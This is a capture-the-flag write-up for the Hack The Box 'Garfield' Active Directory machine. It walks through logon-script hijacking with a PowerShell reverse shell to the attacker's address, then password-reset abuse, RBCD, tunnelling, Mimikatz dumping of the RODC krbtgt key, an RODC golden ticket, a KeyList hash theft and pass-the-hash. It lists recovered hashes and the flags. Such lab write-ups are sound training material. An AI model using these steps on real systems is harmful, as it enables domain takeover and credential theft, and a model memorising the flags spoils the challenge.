# HTB Garfield Writeup

**Target:** `10.129.189.58`  
**Domain:** `garfield.htb`  
**Domain controller:** `DC01.garfield.htb`  
**Starting credentials:** `j.arbuckle : Th1sD4mnC4t!@1978`

This was an assumed-breach Active Directory machine. The foothold came from a narrowly scoped write permission on `l.wilson`'s `scriptPath` attribute, followed by a logon-script callback. From there, a password-reset right led to `l.wilson_adm`; that account had the rights needed to compromise the internal read-only domain controller (RODC) and abuse its replication policy.

## Attack path

```text
j.arbuckle
  └─ write scriptPath for l.wilson + writable NETLOGON script
       └─ reverse shell as l.wilson
            └─ ForceChangePassword on l.wilson_adm
                 └─ RODC Administrators + WriteAccountRestrictions
                      └─ RBCD to RODC01 as Administrator
                           └─ SYSTEM on RODC01; extract krbtgt_8245 AES key
                                └─ RODC golden ticket + KeyList request to DC01
                                     └─ Administrator NTLM hash; root flag
```

## 1. Reconnaissance

The target exposed the expected Active Directory services, plus WinRM and port 2179 (Hyper-V VMConnect):

```text
53, 88, 135, 139, 389, 445, 464, 593, 636, 2179,
3268, 3269, 3389, 5985, 9389, and dynamic RPC ports
```

An all-port TCP scan and service scan:

```bash
nmap -p- --min-rate 2000 -T4 -Pn -oN nmap-all.txt 10.129.189.58
nmap -sC -sV -Pn -p53,88,135,139,389,445,464,593,636,2179,3268,3269,3389,5985,9389 \
  -oN nmap-services.txt 10.129.189.58
```

The RDP certificate and LDAP data identified `DC01.garfield.htb` and the `garfield.htb` domain. The DC clock was eight hours ahead of the attacker host. That matters for Kerberos; the ticket commands below use `faketime` to present the DC-aligned time without changing the host clock.

Set the attacker-side names and callback address as appropriate for your VPN session. In this run, the HTB VPN address was `10.10.17.145`:

```bash
echo '10.129.189.58 DC01.garfield.htb garfield.htb' | sudo tee -a /etc/hosts
ip -brief addr show tun0
```

## 2. Find the hidden `scriptPath` permission

The starting account can write selected attributes on several users. The important entry is `scriptPath` on `Liz Wilson`, whose logon name is `l.wilson`:

```bash
bloodyAD -d garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' \
  --host 10.129.189.58 get writable --otype USER --detail
```

The scoped attribute permission is easy to miss in graph-based AD enumeration. `scriptPath` causes Windows to run a script at logon, and the domain's SYSVOL `scripts` directory was writable with the starting credentials. Together, those permissions let us choose both the script path and its contents.

## 3. Hijack the logon script and get a shell as `l.wilson`

Create `share/user.bat`, replacing `10.10.17.145` with the current attacker VPN address if it differs:

```bat
@echo off
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$c=New-Object Net.Sockets.TCPClient('10.10.17.145',9001);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$x=(New-Object Text.ASCIIEncoding).GetBytes($r+'PS '+(pwd).Path+'> ');$s.Write($x,0,$x.Length);$s.Flush()};$c.Close()"
```

Start a listener before changing the attribute:

```bash
nc -lvnp 9001
```

Upload the batch file to `SYSVOL\\garfield.htb\\scripts`. This Impacket snippet was used because `smbclient` was not installed in the environment:

```bash
python3 - <<'PY'
from impacket.smbconnection import SMBConnection

target = '10.129.189.58'
conn = SMBConnection('DC01.garfield.htb', target)
conn.login('j.arbuckle', 'Th1sD4mnC4t!@1978', 'GARFIELD')
with open('share/user.bat', 'rb') as f:
    conn.putFile('SYSVOL', r'\\garfield.htb\scripts\user.bat', f.read)
conn.logoff()
PY
```

Point Liz Wilson's `scriptPath` at the uploaded file:

```bash
bloodyAD -d garfield.htb -u 'j.arbuckle' -p 'Th1sD4mnC4t!@1978' \
  --host 10.129.189.58 \
  set object 'CN=Liz Wilson,CN=Users,DC=garfield,DC=htb' scriptPath -v user.bat
```

The box's logon simulation triggered the script. Re-running the `set object` command also triggered it during this run. The callback arrived as `garfield\\l.wilson` on `DC01`.

## 4. Reset `l.wilson_adm`'s password and collect the user flag

`l.wilson` has a `ForceChangePassword` right over `l.wilson_adm`. From the reverse shell, use the AD password-reset API through ADSI:

```powershell
$u = [ADSI]'LDAP://CN=Liz Wilson ADM,CN=Users,DC=garfield,DC=htb'
$u.SetPassword('H4ck3dPass2026')
$u.SetInfo()
```

Connect over WinRM and read the user flag:

```bash
evil-winrm -i 10.129.189.58 -u l.wilson_adm -p 'H4ck3dPass2026'
```

```powershell
type C:\Users\l.wilson_adm\Desktop\user.txt
```

**User flag:** `db07e874bc122b1530c009d14ed7d6cd`

## 5. Add `l.wilson_adm` to RODC Administrators

From the WinRM session on `DC01`:

```powershell
Add-ADGroupMember -Identity 'RODC Administrators' -Members 'l.wilson_adm'
Get-ADGroupMember 'RODC Administrators' | Select-Object Name,SamAccountName
```

Reconnect WinRM after the membership change if you need a fresh logon token for later operations.

## 6. Configure RBCD against `RODC01$`

Create a controlled computer account with the starting credentials, then use `l.wilson_adm`'s write permission on the RODC computer object to configure resource-based constrained delegation:

```bash
addcomputer.py 'garfield.htb/j.arbuckle:Th1sD4mnC4t!@1978' \
  -computer-name 'FAKEPC$' -computer-pass 'FakePass123!' \
  -dc-ip 10.129.189.58

bloodyAD -d garfield.htb -u l.wilson_adm -p 'H4ck3dPass2026' \
  --host 10.129.189.58 add rbcd 'RODC01$' 'FAKEPC$'
```

Request a CIFS ticket for `RODC01` while impersonating Administrator. Use `faketime` for the eight-hour clock skew:

```bash
faketime -f '+8h' getST.py \
  -spn cifs/RODC01.garfield.htb \
  -impersonate Administrator \
  -dc-ip 10.129.189.58 \
  'garfield.htb/FAKEPC$:FakePass123!'
```

This creates `Administrator@cifs_RODC01.garfield.htb@GARFIELD.HTB.ccache`.

## 7. Tunnel to the internal RODC and get SYSTEM

`RODC01` is on the internal address `192.168.100.2`; it is not directly reachable from the attacker. Chisel provides a reverse SOCKS tunnel through `DC01`.

On the attacker, start Chisel and a simple HTTP server. The Windows Chisel binary is downloaded to `DC01` through that server:

```bash
/tmp/chisel-linux server --reverse --port 8443
python3 -m http.server 8888 --directory /tmp
```

The workspace already contained the matching binaries at `/tmp/chisel-linux` and `/tmp/chisel-windows.exe`. In a clean environment, download the Linux amd64 and Windows amd64 builds from the [official Chisel releases](https://github.com/jpillora/chisel/releases) and place them at those paths (or adjust the commands below).

In the WinRM session on `DC01`:

```powershell
Invoke-WebRequest -Uri 'http://10.10.17.145:8888/chisel-windows.exe' `
  -OutFile 'C:\Users\l.wilson_adm\Documents\chisel.exe'

Start-Process -FilePath 'C:\Users\l.wilson_adm\Documents\chisel.exe' `
  -ArgumentList 'client 10.10.17.145:8443 R:socks' -WindowStyle Hidden
```

Create `/tmp/proxychains.conf` on the attacker:

```text
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
```

Use the delegated ticket through the tunnel. The ticket is for `cifs/RODC01.garfield.htb`, and `-target-ip` points the SMB connection through the proxy to the internal RODC address:

```bash
KRB5CCNAME="$PWD/Administrator@cifs_RODC01.garfield.htb@GARFIELD.HTB.ccache" \
proxychains4 -f /tmp/proxychains.conf -q faketime -f '+8h' \
  psexec.py -k -no-pass -target-ip 192.168.100.2 \
  'garfield.htb/Administrator@RODC01.garfield.htb' 'whoami'
```

The command returned `nt authority\\system`, confirming SYSTEM on `RODC01`.

## 8. Extract the RODC `krbtgt_8245` key

Download Mimikatz on the attacker, then serve it to `DC01`. The official Mimikatz release archive contains the x64 executable:

```bash
curl -fL 'https://github.com/gentilkiwi/mimikatz/releases/latest/download/mimikatz_trunk.zip' \
  -o /tmp/mimikatz_trunk.zip
mkdir -p /tmp/mimikatz
unzip -oq /tmp/mimikatz_trunk.zip 'x64/mimikatz.exe' -d /tmp/mimikatz
cp /tmp/mimikatz/x64/mimikatz.exe /tmp/mimikatz.exe
```

From the `DC01` WinRM session, download Mimikatz locally to `DC01`, establish a PowerShell remoting session to the RODC, and copy the binary to `RODC01`'s Windows Temp directory:

```powershell
$ProgressPreference = 'SilentlyContinue'
Invoke-WebRequest -Uri 'http://10.10.17.145:8888/mimikatz.exe' `
  -OutFile 'C:\Users\l.wilson_adm\Documents\mimikatz.exe'

$cred = New-Object System.Management.Automation.PSCredential(
  'garfield.htb\l.wilson_adm',
  (ConvertTo-SecureString 'H4ck3dPass2026' -AsPlainText -Force)
)
$s = New-PSSession -ComputerName RODC01.garfield.htb -Credential $cred
$bytes = [IO.File]::ReadAllBytes('C:\Users\l.wilson_adm\Documents\mimikatz.exe')
Invoke-Command -Session $s -ScriptBlock {
  param($data)
  [IO.File]::WriteAllBytes('C:\Windows\Temp\mimikatz.exe', $data)
} -ArgumentList (,$bytes)
```

Run Mimikatz as SYSTEM through the same `psexec.py` tunnel command:

```bash
KRB5CCNAME="$PWD/Administrator@cifs_RODC01.garfield.htb@GARFIELD.HTB.ccache" \
proxychains4 -f /tmp/proxychains.conf -q faketime -f '+8h' \
  psexec.py -k -no-pass -target-ip 192.168.100.2 \
  'garfield.htb/Administrator@RODC01.garfield.htb' \
  'C:\Windows\Temp\mimikatz.exe privilege::debug "lsadump::lsa /inject /name:krbtgt_8245" exit'
```

The relevant output was:

```text
User : krbtgt_8245
NTLM : 445aa4221e751da37a10241d962780e2
aes256_hmac (4096) : d6c93cbe006372adb8403630f9e86594f52c8105a52f9b21fef62e9c7a75e240
```

The AES256 key is needed to forge a RODC-specific golden ticket.

## 9. Update the RODC password replication policy

`l.wilson_adm` can write both `msDS-RevealOnDemandGroup` and `msDS-NeverRevealGroup` on the RODC computer object. Set the allowed list to include Administrator and the existing Allowed RODC Password Replication Group, then clear the deny list:

```bash
bloodyAD -d garfield.htb -u l.wilson_adm -p 'H4ck3dPass2026' \
  --host 10.129.189.58 \
  set object 'CN=RODC01,OU=Domain Controllers,DC=garfield,DC=htb' \
  msDS-RevealOnDemandGroup \
  -v 'CN=Allowed RODC Password Replication Group,CN=Users,DC=garfield,DC=htb' \
  -v 'CN=Administrator,CN=Users,DC=garfield,DC=htb'

bloodyAD -d garfield.htb -u l.wilson_adm -p 'H4ck3dPass2026' \
  --host 10.129.189.58 \
  set object 'CN=RODC01,OU=Domain Controllers,DC=garfield,DC=htb' \
  msDS-NeverRevealGroup
```

The `bloodyAD set object` commands worked in this run. `Set-ADComputer` returned an access-rights error from the WinRM session even though the LDAP attributes were writable; using `bloodyAD` against the object directly avoided that issue.

## 10. Forge the RODC golden ticket and get a real Administrator TGT

Rubeus v2.3.3 was used because it supports the `/rodcNumber` golden-ticket option and the `/keyList` TGS request. Download it to the attacker from SharpCollection and serve it to `DC01`:

```bash
curl -fL 'https://github.com/Flangvik/SharpCollection/raw/master/NetFramework_4.7_x64/Rubeus.exe' \
  -o /tmp/Rubeus.exe
```

From `DC01` WinRM:

```powershell
Invoke-WebRequest -Uri 'http://10.10.17.145:8888/Rubeus.exe' `
  -OutFile 'C:\Users\l.wilson_adm\Documents\Rubeus.exe'

$rubeus = 'C:\Users\l.wilson_adm\Documents\Rubeus.exe'
& $rubeus golden /rodcNumber:8245 /flags:forwardable,renewable,enc_pa_rep `
  /nowrap /outfile:C:\Users\l.wilson_adm\Documents\rodc_golden.kirbi `
  /aes256:d6c93cbe006372adb8403630f9e86594f52c8105a52f9b21fef62e9c7a75e240 `
  /user:Administrator /id:500 /domain:garfield.htb `
  /sid:S-1-5-21-2502726253-3859040611-225969357
```

Rubeus writes a timestamped `.kirbi` file. Select it, then ask **DC01** for the KeyList ticket:

```powershell
$tgt = (Get-ChildItem 'C:\Users\l.wilson_adm\Documents\*Administrator_to_krbtgt*.kirbi' |
  Sort-Object LastWriteTime -Descending | Select-Object -First 1).FullName

& $rubeus asktgs /enctype:aes256 /keyList `
  /service:krbtgt/garfield.htb /dc:DC01.garfield.htb `
  /ticket:$tgt /nowrap `
  /outfile:C:\Users\l.wilson_adm\Documents\admin_tgt.kirbi
```

The KeyList response contained the Administrator NTLM hash:

```text
EE238F6DEBC752010428F20875B092D5
```

The KeyList request must be made to the writable DC with the forged RODC TGT. A direct KeyList request to the RODC did not work; the successful exchange here was Rubeus `asktgs /keyList` against `DC01`.

## 11. Read the root flag

Use the recovered Administrator hash with Evil-WinRM:

```bash
evil-winrm -i 10.129.189.58 -u Administrator \
  -H EE238F6DEBC752010428F20875B092D5
```

```powershell
type C:\Users\Administrator\Desktop\root.txt
```

**Root flag:** `efe9fa9778226d24860ed3bb89ea1f74`

## Credentials and keys recovered

| Account or key | Value | How it was used |
|---|---|---|
| `j.arbuckle` | `Th1sD4mnC4t!@1978` | Starting account |
| `l.wilson_adm` | `H4ck3dPass2026` | Set through `l.wilson`'s delegated password-reset right |
| `FAKEPC$` | `FakePass123!` | Controlled machine account for RBCD |
| `krbtgt_8245` AES256 | `d6c93cbe006372adb8403630f9e86594f52c8105a52f9b21fef62e9c7a75e240` | Forged RODC golden ticket |
| `Administrator` NTLM | `EE238F6DEBC752010428F20875B092D5` | Pass-the-hash to WinRM on DC01 |

## Notes

- Use the current HTB VPN interface address in the reverse shell, HTTP URLs, and Chisel commands. The value `10.10.17.145` is specific to this run.
- Kerberos requests failed unless the attacker-side process used the DC-aligned clock. The commands used `faketime -f '+8h'` because the DC was eight hours ahead.
- Do not change the password of `RODC01$`; its machine-account password is needed for the RODC's replication relationship.
- The first shell callback can take a short time. Keep the listener running and reapply the `scriptPath` value if the simulator has not triggered it.
- The RODC is internal-only at `192.168.100.2`; the reverse SOCKS tunnel carries the ticketed SMB traffic from the attacker through `DC01`.

## References

- [Logon-script hijacking, the hidden `scriptPath` ACE, and RBCD on Garfield](https://logandawson.com/writeups/season10/garfield/)
- [Garfield RODC golden-ticket and KeyList sequence](https://www.havocsec.dev/pentesting/hackthebox/garfield-hackthebox-writeup--hard-windows-active-directory-machine-walkthrough)
- [Mimikatz releases](https://github.com/gentilkiwi/mimikatz/releases)
- [Rubeus release information](https://github.com/GhostPack/Rubeus/releases)
- [Chisel releases](https://github.com/jpillora/chisel/releases)
